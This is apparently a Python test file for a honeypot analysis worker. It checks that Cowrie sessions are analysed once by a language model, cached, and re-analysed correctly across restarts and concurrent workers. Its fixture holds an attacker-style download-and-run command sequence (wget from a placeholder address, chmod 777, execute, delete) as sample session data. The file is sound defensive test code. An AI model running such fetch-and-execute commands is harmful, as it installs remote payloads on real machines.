"""One session is analysed once, one transcript is asked about once, and a
session that goes on is analysed again: after a restart, with two workers at
once, and while a search doesn't see the newest documents yet."""

import itertools
import sys
import unittest
from datetime import UTC, datetime, timedelta
from pathlib import Path
from unittest.mock import MagicMock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
sys.path.insert(0, str(Path(__file__).resolve().parent))

import worker  # noqa: E402
from contracts import SessionAnalysis  # noqa: E402
from elasticsearch import ConflictError, NotFoundError  # noqa: E402
from test_worker import config  # noqa: E402

EVENTS = "honeypot-v2-cowrie"


def ago(**delta):
    return (datetime.now(UTC) - timedelta(**delta)).isoformat()


class Store:
    """As much of Elasticsearch as the worker uses. Like the real one it reads
    single documents at once, and finds new ones only after a refresh."""

    def __init__(self):
        self.now = {}
        self.visible = {}
        self.writes = []
        self.seq = itertools.count()
        self.before_write = None

    def refresh(self, index=None):
        for name in [index] if index else list(self.now):
            self.visible[name] = {
                key: (dict(doc), seq) for key, (doc, seq) in self.now.get(name, {}).items()
            }

    def _write(self, index, id, doc, create=False, if_seq_no=None, if_primary_term=None):
        if self.before_write:
            hook, self.before_write = self.before_write, None
            if not hook(doc):
                self.before_write = hook
        docs = self.now.setdefault(index, {})
        have = docs.get(id)
        if (create and have) or (if_seq_no is not None and (not have or have[1] != if_seq_no)):
            raise ConflictError("conflict", meta=MagicMock(status=409), body={})
        seq = next(self.seq)
        docs[id] = (doc, seq)
        self.writes.append((index, id))
        return {"_seq_no": seq, "_primary_term": 1}

    def index(self, index, id, document, op_type=None, refresh=False, **unchanged):
        stored = self._write(index, id, dict(document), create=op_type == "create", **unchanged)
        if refresh:
            self.refresh(index)
        return stored

    def create(self, index, id, document):
        return self._write(index, id, dict(document), create=True)

    def get(self, index, id):
        found = self.now.get(index, {}).get(id)
        if not found:
            body = {"_index": index, "_id": id, "found": False}
            raise NotFoundError("none", meta=MagicMock(status=404), body=body)
        return {"_source": dict(found[0]), "_seq_no": found[1], "_primary_term": 1}

    def update(self, index, id, doc, **unchanged):
        return self._write(index, id, {**self.get(index, id)["_source"], **doc}, **unchanged)

    def delete(self, index, id, **unchanged):
        self.get(index, id)
        self._write(index, id, {}, **unchanged)
        del self.now[index][id]

    def search(self, index, body=None, query=None, sort=None, size=None, **_):
        body = body or {"query": query, "sort": sort, "size": size}
        index = EVENTS if index == "honeypot-v2-*" else index
        ((field, order),) = body["sort"][0].items()
        hits = [
            {"_id": key, "_index": index, "_seq_no": seq, "_primary_term": 1, "_source": dict(doc)}
            for key, (doc, seq) in self.visible.get(index, {}).items()
            if matches(doc, body["query"])
        ]
        hits.sort(key=lambda hit: str(hit["_source"].get(field)), reverse=order["order"] == "desc")
        return {"hits": {"hits": hits[: body["size"]]}}


def value_of(doc, field):
    for part in field.split("."):
        doc = doc.get(part) if isinstance(doc, dict) else None
    return doc


def matches(doc, query):
    ((kind, what),) = query.items()
    if kind == "bool":
        return (
            all(matches(doc, q) for q in what.get("filter", []))
            and (not what.get("should") or any(matches(doc, q) for q in what["should"]))
            and not any(matches(doc, q) for q in what.get("must_not", []))
        )
    ((field, wanted),) = what.items()
    have = value_of(doc, field)
    if kind == "term":
        return have == wanted
    if kind == "terms":
        return have in wanted
    assert kind == "range"
    if have is None:
        return False
    compare = {
        "gt": lambda a, b: a > b,
        "gte": lambda a, b: a >= b,
        "lte": lambda a, b: a <= b,
    }
    return all(
        str(limit).startswith("now-") or compare[name](have, limit)
        for name, limit in wanted.items()
    )


class Model:
    def __init__(self, summary="A script was downloaded and run."):
        self.asked = []
        self.summary = summary
        self.during = None

    def model_digest(self):
        return "a" * 64

    def analyze(self, prompt, _schema):
        self.asked.append(prompt)
        if self.during:
            during, self.during = self.during, None
            during()
        return (
            SessionAnalysis(
                summary=self.summary,
                intent="payload-deployment",
                mitre_attack=[],
                iocs=[],
                severity="high",
                confidence="high",
            ),
            {"prompt_tokens": 1, "output_tokens": 1},
        )


SCRIPT = ["cd /tmp", "wget http://198.51.100.7/i", "chmod 777 i", "./i", "rm i"]


class SessionRepeatsTests(unittest.TestCase):
    def setUp(self):
        self.store = Store()
        self.model = Model()

    def one(self, model=None, **changes):
        return worker.LLMWorker(config(**changes), es=self.store, model=model or self.model)

    def waiting(self, session, commands=SCRIPT, last_seen=None, **fields):
        """A waiting session as every version of the worker has written it."""
        accumulator = worker.SessionAccumulator(session, commands=list(commands), closed=True)
        document = {
            **accumulator.document(),
            "command_count": len(commands),
            "last_seen": last_seen or ago(hours=1),
            **fields,
        }
        self.store.index(worker.STATE_INDEX, accumulator.state_id, document)
        self.store.refresh()
        return accumulator.state_id

    def event(self, session, number, kind="cowrie.command.input", command="id", **when):
        document = {
            "@timestamp": ago(**(when or {"minutes": 30 - number})),
            "honeypot": {"session": session, "eventid": kind, "input": command},
        }
        self.store.index(EVENTS, f"{session}-{number}", document)
        self.store.refresh()

    def cycle(self, one):
        one.collect_session_events()
        self.store.refresh()
        done = one.analyze_ready_sessions()
        self.store.refresh()
        return done

    def analyses(self):
        return {
            doc["session_id"]: doc
            for doc, _ in self.store.now.get(worker.ANALYSIS_INDEX, {}).values()
        }

    def times_written(self, index=worker.ANALYSIS_INDEX):
        counts = {}
        for name, key in self.store.writes:
            if name == index:
                counts[key] = counts.get(key, 0) + 1
        return set(counts.values())

    def unfinished(self):
        return [
            doc["session_id"]
            for doc, _ in self.store.now[worker.STATE_INDEX].values()
            if doc.get("kind") == "session_accumulator" and not doc["finalized"]
        ]

    def test_the_same_transcript_in_one_cycle_is_asked_about_once(self):
        for name in ("a", "b", "c"):
            self.waiting(name)
        self.assertEqual(self.one().analyze_ready_sessions(), 3)
        self.assertEqual(len(self.model.asked), 1)
        docs = self.analyses()
        original = [doc for doc in docs.values() if not doc["cache_hit"]]
        self.assertEqual(len(original), 1)
        self.assertEqual(
            {doc["reused_from"] for doc in docs.values() if doc["cache_hit"]},
            {original[0]["analysis_id"]},
        )

    def test_a_worker_stopped_before_it_noted_the_analysis_does_not_repeat_itself(self):
        state_id = self.waiting("a")
        before = self.store.get(worker.STATE_INDEX, state_id)["_source"]
        self.one().analyze_ready_sessions()
        # What a kill between the two writes leaves behind.
        self.store.index(worker.STATE_INDEX, state_id, before)
        self.store.refresh()
        self.one().analyze_ready_sessions()
        self.assertEqual(len(self.model.asked), 1)
        self.assertFalse(self.analyses()["a"]["cache_hit"], "the original stays the original")
        self.assertEqual(self.times_written(), {1})
        self.assertEqual(self.unfinished(), [])

    def test_a_transcript_of_a_stopped_worker_is_free_again_after_a_while(self):
        self.waiting("a")
        self.model.during = lambda: (_ for _ in ()).throw(KeyboardInterrupt)
        stopped = self.one()
        stopped.release_transcript = lambda *_: None
        with self.assertRaises(KeyboardInterrupt):
            stopped.analyze_ready_sessions()
        self.store.refresh()
        self.waiting("b")
        self.assertEqual(self.one().analyze_ready_sessions(), 0, "it may still be at work")
        for key, (doc, seq) in list(self.store.now[worker.STATE_INDEX].items()):
            if doc.get("claimed_until"):
                self.store.now[worker.STATE_INDEX][key] = (
                    {**doc, "claimed_until": ago(seconds=1)},
                    seq,
                )
        self.store.refresh()
        self.assertEqual(self.one().analyze_ready_sessions(), 2)
        self.assertEqual(self.unfinished(), [])

    def test_two_workers_at_once_ask_once_and_write_each_analysis_once(self):
        for name in ("a", "b", "c"):
            self.waiting(name)
        other = self.one()
        self.model.during = other.analyze_ready_sessions
        self.one().analyze_ready_sessions()
        self.store.refresh()
        other.analyze_ready_sessions()
        self.assertEqual(len(self.model.asked), 1)
        self.assertEqual(set(self.analyses()), {"a", "b", "c"})
        self.assertEqual(self.times_written(), {1})
        self.assertEqual(self.unfinished(), [])

    def test_two_workers_at_once_count_every_event(self):
        for number in range(5):
            self.event("a", number)
        first, second = self.one(), self.one()

        def another_event_is_counted_in_between(doc):
            if doc.get("command_count") != 5:
                return False
            self.event("a", 5)
            second.collect_session_events()
            return True

        self.store.before_write = another_event_is_counted_in_between
        first.collect_session_events()
        state = self.store.get(worker.STATE_INDEX, worker.SessionAccumulator("a").state_id)
        self.assertEqual(state["_source"]["command_count"], 6)

    def test_a_session_that_goes_on_is_analysed_again(self):
        for number in range(5):
            self.event("a", number)
        one = self.one()
        self.assertEqual(self.cycle(one), 1)
        self.event("a", 5, command="wget http://198.51.100.9/second", seconds=20)
        self.assertEqual(self.cycle(one), 0, "it is not over yet")
        self.event("a", 6, kind="cowrie.session.closed", seconds=10)
        self.assertEqual(self.cycle(one), 1)
        self.assertEqual(len(self.model.asked), 2)
        self.assertEqual(len(self.analyses()["a"]["event_ids"]), 7)
        self.assertEqual(self.cycle(one), 0)

    def test_a_session_that_only_ends_is_not_analysed_again(self):
        for number in range(5):
            self.event("a", number)
        one = self.one()
        self.assertEqual(self.cycle(one), 1)
        self.event("a", 5, kind="cowrie.session.closed")
        self.assertEqual(self.cycle(one), 0)
        state = self.store.get(worker.STATE_INDEX, worker.SessionAccumulator("a").state_id)
        self.assertTrue(state["_source"]["closed"])
        self.assertEqual(self.times_written(), {1})

    def test_a_session_that_goes_on_while_it_is_analysed_waits_again(self):
        for number in range(5):
            self.event("a", number)
        one = self.one()
        one.collect_session_events()
        self.store.refresh()

        def goes_on():
            self.event("a", 5, command="uname -a")
            self.one().collect_session_events()

        self.model.during = goes_on
        one.analyze_ready_sessions()
        self.assertEqual(self.unfinished(), ["a"])

    def test_a_new_transcript_goes_before_older_repeats(self):
        one = self.one()
        self.waiting("first")
        one.analyze_ready_sessions()
        for number in range(30):
            self.waiting(f"again-{number}", last_seen=ago(hours=20, minutes=-number))
        self.waiting("new", ["id", "w", "ls", "uname", "ps"], last_seen=ago(minutes=1))
        self.assertEqual(one.analyze_ready_sessions(), 20, "no more in a cycle than before")
        docs = self.analyses()
        self.assertFalse(docs["new"]["cache_hit"])
        self.assertIn("again-0", docs)
        self.assertNotIn("again-29", docs)

    def test_the_bound_of_a_cycle_can_be_raised_without_asking_more(self):
        one = self.one(max_sessions_per_cycle=25, max_jobs_per_cycle=1)
        for number in range(30):
            self.waiting(f"s-{number}")
        self.waiting("other", ["id", "w", "ls", "uname", "ps"])
        self.assertEqual(one.analyze_ready_sessions(), 25)
        self.assertEqual(len(self.model.asked), 1)

    def test_a_script_with_another_address_shares_the_verdict_but_not_the_indicators(self):
        self.waiting("a")
        self.waiting("b", [line.replace("198.51.100.7", "203.0.113.9") for line in SCRIPT])
        self.waiting("c", [line.replace("/i", "/j") for line in SCRIPT])
        self.assertEqual(self.one().analyze_ready_sessions(), 3)
        docs = self.analyses()
        self.assertEqual(len(self.model.asked), 2, "another file name is another transcript")
        self.assertEqual(docs["b"]["reused_from"], docs["a"]["analysis_id"])
        self.assertIn("203.0.113.9", str(docs["b"]["iocs"]))
        self.assertNotIn("198.51.100.7", str(docs["b"]["iocs"]))

    def test_a_summary_that_names_an_address_is_not_given_to_another_address(self):
        self.model.summary = "A script was loaded from 198.51.100.7 and run."
        self.waiting("a")
        self.waiting("b", [line.replace("198.51.100.7", "203.0.113.9") for line in SCRIPT])
        self.assertEqual(self.one().analyze_ready_sessions(), 2)
        self.assertEqual(len(self.model.asked), 2)
        self.assertEqual(self.analyses()["b"]["reused_from"], "")

    def test_an_address_in_a_summary_is_seen_however_it_is_written(self):
        """At the end of a sentence, and with its dots in brackets."""
        other = [line.replace("198.51.100.7", "203.0.113.9") for line in SCRIPT]
        for address in ("198.51.100.7", "198[.]51[.]100[.]7", "198.51.100[.]7"):
            with self.subTest(address):
                self.setUp()
                self.model.summary = f"A script was run that had been loaded from {address}."
                self.waiting("a")
                self.waiting("b", other)
                self.assertEqual(self.one().analyze_ready_sessions(), 2)
                self.assertEqual(len(self.model.asked), 2)
                self.assertEqual(self.analyses()["b"]["reused_from"], "")
                self.assertEqual(worker.addresses_in(self.model.summary), {"198.51.100.7"})
        self.assertEqual(worker.addresses_in("version 1.2.3.4.5"), set())

    def test_a_model_that_is_not_there_uses_up_no_attempt(self):
        self.waiting("a")
        self.model.model_digest = MagicMock(side_effect=worker.ModelRequestError("down"))
        for _ in range(4):
            self.assertEqual(self.one().analyze_ready_sessions(), 0)
        self.assertEqual(self.unfinished(), ["a"])
        self.assertEqual(self.analyses(), {})

    def test_a_transcript_that_fails_takes_one_attempt_a_cycle(self):
        for name in ("a", "b", "c"):
            self.waiting(name)
        self.model.analyze = MagicMock(side_effect=worker.ModelResponseError("bad"))
        one = self.one()
        self.assertEqual(one.analyze_ready_sessions(), 0)
        self.assertEqual(self.model.analyze.call_count, 1)
        self.assertEqual(len(self.unfinished()), 3)
        claims = [key for key in self.store.now[worker.STATE_INDEX] if key.startswith("claim-")]
        self.assertEqual(claims, [], "nobody waits for a transcript nobody works on")


if __name__ == "__main__":
    unittest.main()
